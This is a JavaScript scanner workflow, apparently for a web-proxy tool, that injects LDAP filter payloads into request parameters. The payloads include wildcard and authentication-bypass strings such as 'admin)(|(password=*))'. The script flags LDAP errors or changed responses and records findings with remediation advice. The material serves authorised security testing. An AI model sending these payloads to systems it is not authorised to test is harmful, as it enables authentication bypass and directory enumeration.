/**
 * ============================================================================
 *  ACTIVE WORKFLOW — LDAP Injection Prober
 * ============================================================================
 *  WHAT IT DOES
 *    Injects LDAP metacharacters/filters ( *  )(  |  &  (|(uid=*)) ) into
 *    params and watches for LDAP error signatures or a response change that
 *    suggests filter manipulation (e.g. a wildcard returning more results /
 *    auth bypass). Covers OWASP LDAP Injection Prevention.
 *
 *  HOW TO RUN  (ACTIVE — right-click a login/search request)
 * ============================================================================
 */
export async function run({ request }, sdk) {
  if (!request) { sdk.console.log("no request"); return; }
  const bodyStr = (b) => { try { if (b && b.toText) return b.toText(); if (b && b.toRaw) return sdk.asString(b.toRaw()); return b ? sdk.asString(b) : ""; } catch (e) { return ""; } };
  const errRe = /(LDAP:|javax\.naming|InvalidSearchFilter|com\.sun\.jndi|ldap_search|AcceptSecurityContext|DSID-|Bad search filter)/i;
  const payloads = ["*", "*)(uid=*", "*)(|(uid=*))", "admin)(|(password=*))", "*))%00", "x' )|( '1'='1"];
  const params = (request.getQuery() || "").split("&").filter(Boolean).map((p) => p.split("=")[0]);
  if (!params.length) { sdk.console.log("LDAP: no query params (try the login body manually)."); return; }
  let base; try { base = await sdk.requests.send(request.toSpec()); } catch (e) { sdk.console.log("LDAP: baseline failed"); return; }
  const baseLen = bodyStr(base.response.getBody()).length, baseCode = base.response.getCode();
  let hit = false;
  for (const name of params) for (const pl of payloads) {
    const spec = request.toSpec();
    const parts = (request.getQuery() || "").split("&").filter(Boolean).filter((p) => p.split("=")[0] !== name);
    parts.push(name + "=" + encodeURIComponent(pl));
    try { spec.setQuery(parts.join("&")); } catch (e) { continue; }
    let res; try { res = await sdk.requests.send(spec); } catch (e) { continue; }
    const body = bodyStr(res.response.getBody());
    const len = body.length, code = res.response.getCode();
    if (errRe.test(body)) {
      hit = true;
      sdk.console.log(`[LDAP] error signature on "${name}": ${pl}`);
      await sdk.findings.create({ title: `LDAP injection (error) — "${name}"`, description: `Parameter "${name}" on ${request.getPath()} (${request.getHost()}) produced an LDAP error for:\n  ${pl}\nTest filter-based auth bypass and attribute enumeration. Fix: escape LDAP special chars, use allow-lists, parameterised filters. See payloads/ldap-xpath/.`, reporter: "Active: LDAP Injection", request: res.request });
      break;
    }
    if (Math.abs(len - baseLen) > Math.max(60, baseLen * 0.3) || (code !== baseCode && code < 400)) {
      hit = true;
      sdk.console.log(`[LDAP] response change on "${name}" (${baseCode}/${baseLen} -> ${code}/${len}): ${pl}`);
      await sdk.findings.create({ title: `Possible LDAP injection — "${name}"`, description: `Wildcard/filter injection on "${name}" (${pl}) markedly changed the response (${baseCode}/${baseLen} -> ${code}/${len}) on ${request.getPath()} (${request.getHost()}). Possible filter manipulation / auth bypass. Verify. See payloads/ldap-xpath/.`, reporter: "Active: LDAP Injection", request: res.request });
      break;
    }
  }
  if (!hit) sdk.console.log("LDAP: no error or significant change from LDAP metacharacters.");
}
